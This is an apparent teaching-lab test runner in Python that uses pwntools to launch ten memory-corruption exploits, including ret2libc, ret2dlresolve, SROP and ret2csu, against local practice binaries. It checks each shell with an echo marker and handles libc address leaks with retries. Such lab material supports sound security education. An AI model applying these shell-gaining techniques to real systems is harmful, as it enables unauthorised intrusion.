#!/usr/bin/env python3
"""Run all seven exploits against the real binaries (native Linux).

This is the script to use on a normal Linux host (or inside the provided
Docker image).  It drives each exploit with pwntools, sends a marker command
to the shell it obtains, and verifies that the marker comes back.

    python3 src/run_all.py            # everything
    python3 src/run_all.py ret2text   # one target
"""
from __future__ import annotations

import os
import sys
import time
from pathlib import Path

LAB_ROOT = Path(__file__).absolute().parents[1]
sys.path.insert(0, str(LAB_ROOT / "src"))
sys.path.insert(0, str(LAB_ROOT / "src" / "basic"))
sys.path.insert(0, str(LAB_ROOT / "src" / "advanced"))

from pwn import ELF, context, process, u32, u64  # noqa: E402

from common import targets  # noqa: E402

TIMEOUT = 8.0


def _needs_loader(path) -> bool:
    """True for dynamic ELFs; static binaries must run directly."""
    from elftools.elf.elffile import ELFFile

    try:
        with open(path, "rb") as f:
            elf = ELFFile(f)
            return any(seg["p_type"] == "PT_INTERP" for seg in elf.iter_segments())
    except Exception:
        return False


def _spawn(name: str):
    binary = targets.binary(name)
    loader = os.environ.get("LAB2_LOADER") if _needs_loader(binary) else None
    if loader:
        libdir = os.environ.get("LAB2_LIBDIR", str(targets.BIN_DIR))
        # ret2shellcode jumps into .bss and therefore needs the kernel's
        # READ_IMPLIES_EXEC personality, which an external loader would drop.
        if name == "ret2shellcode":
            launcher = LAB_ROOT / "tools" / "exec_personality.py"
            argv = [sys.executable, str(launcher), loader, libdir, str(binary)]
        else:
            argv = [loader, "--library-path", libdir, str(binary)]
    else:
        argv = [str(binary)]
    return process(argv)


def _spawn64(name: str):
    binary = targets.binary(name)
    loader = os.environ.get("LAB2_LOADER64") if _needs_loader(binary) else None
    if loader:
        libdir = os.environ.get("LAB2_LIBDIR64", str(targets.BIN_DIR / "amd64"))
        argv = [loader, "--library-path", libdir, str(binary)]
    else:
        argv = [str(binary)]
    return process(argv)


def _check(io, marker: bytes) -> bool:
    try:
        io.sendline(b"echo " + marker)
        data = io.recvuntil(marker, timeout=TIMEOUT)
        return marker in data
    finally:
        io.close()


def run_ret2text() -> bool:
    import ret2text as exp
    io = _spawn("ret2text")
    io.sendline(exp.build_payload())
    time.sleep(0.2)
    return _check(io, b"PWNED_ret2text")


def run_ret2shellcode() -> bool:
    import ret2shellcode as exp
    io = _spawn("ret2shellcode")
    io.sendline(exp.build_payload())
    time.sleep(0.2)
    return _check(io, b"PWNED_ret2shellcode")


def run_ret2syscall() -> bool:
    import ret2syscall as exp
    io = _spawn("ret2syscall")
    io.sendline(exp.build_payload())
    time.sleep(0.2)
    return _check(io, b"PWNED_ret2syscall")


def run_ret2libc1() -> bool:
    import ret2libc1 as exp
    io = _spawn("ret2libc1")
    io.sendline(exp.build_payload())
    time.sleep(0.2)
    return _check(io, b"PWNED_ret2libc1")


def run_ret2libc2() -> bool:
    import ret2libc2 as exp
    io = _spawn("ret2libc2")
    io.sendline(exp.build_stage1())
    time.sleep(0.2)
    io.sendline(exp.STAGE2)
    time.sleep(0.2)
    return _check(io, b"PWNED_ret2libc2")


def run_ret2libc3() -> bool:
    import ret2libc3 as exp
    # puts() stops at NUL, so a leak can be short; validate the base and retry
    # with a fresh ASLR draw when it is not page aligned.
    for _ in range(5):
        io = _spawn("ret2libc3")
        try:
            io.recvuntil(exp.PROMPT, timeout=TIMEOUT)
            io.sendline(exp.build_stage1())
            data = io.recvuntil(b"\n", timeout=TIMEOUT)
            if not data:
                raise ValueError("empty leak")
            base = exp.libc_base_from_leak(u32(data[:4]))
            io.sendline(exp.build_stage2(base))
            time.sleep(0.2)
            if _check(io, b"PWNED_ret2libc3"):
                return True
        except Exception:
            pass
        finally:
            try:
                io.close()
            except Exception:
                pass
    return False


def run_ret2dlresolve() -> bool:
    import ret2dlresolve as exp
    elf = ELF(str(exp.BIN), checksec=False)
    io = _spawn("ret2dlresolve")
    io.sendline(exp.build_payload(elf))
    time.sleep(0.3)
    return _check(io, b"PWNED_ret2dlresolve")


def run_ret2dlresolve_manual() -> bool:
    import ret2dlresolve_manual as exp
    elf = ELF(str(exp.BIN), checksec=False)
    io = _spawn("ret2dlresolve")
    io.sendline(exp.build_payload(elf))
    time.sleep(0.3)
    return _check(io, b"PWNED_ret2dlresolve_manual")


def run_srop() -> bool:
    import srop as exp
    io = _spawn("ret2syscall")
    io.sendline(exp.build_payload())
    time.sleep(0.2)
    return _check(io, b"PWNED_srop")


def run_ret2csu() -> bool:
    import sys as _sys

    _sys.path.insert(0, str(LAB_ROOT / "src" / "advanced"))
    import ret2csu as exp
    for _ in range(5):
        io = _spawn64("ret2csu")
        try:
            io.send(exp.build_stage1())
            io.recvuntil(b"bye~\n", timeout=TIMEOUT)
            raw = io.recvuntil(b"\n", timeout=TIMEOUT)
            if not raw:
                raise ValueError("empty leak")
            leak = u64(raw[:-1].ljust(8, b"\x00"))
            base = exp.libc_base_from_leak(leak)
            io.send(exp.build_stage2(base))
            time.sleep(0.3)
            if _check(io, b"PWNED_ret2csu"):
                return True
        except Exception:
            pass
        finally:
            try:
                io.close()
            except Exception:
                pass
    return False


CASES = {
    "ret2text": run_ret2text,
    "ret2shellcode": run_ret2shellcode,
    "ret2syscall": run_ret2syscall,
    "ret2libc1": run_ret2libc1,
    "ret2libc2": run_ret2libc2,
    "ret2libc3": run_ret2libc3,
    "ret2dlresolve": run_ret2dlresolve,
    "ret2dlresolve_manual": run_ret2dlresolve_manual,
    "srop": run_srop,
    "ret2csu": run_ret2csu,
}


def main(argv: list[str]) -> int:
    context.clear(arch="i386", os="linux", endian="little")
    context.log_level = "error"
    names = argv[1:] or list(CASES)
    results = {}
    for name in names:
        print(f"[*] running {name} ... ", end="", flush=True)
        try:
            ok = CASES[name]()
        except Exception as exc:  # noqa: BLE001
            import traceback
            traceback.print_exc()
            print(f"ERROR: {exc!r}")
            ok = False
        results[name] = ok
        print("PASS" if ok else "FAIL")
    print()
    for name, ok in results.items():
        print(f"  {'PASS' if ok else 'FAIL'}  {name}")
    return 0 if all(results.values()) else 1


if __name__ == "__main__":
    sys.exit(main(sys.argv))
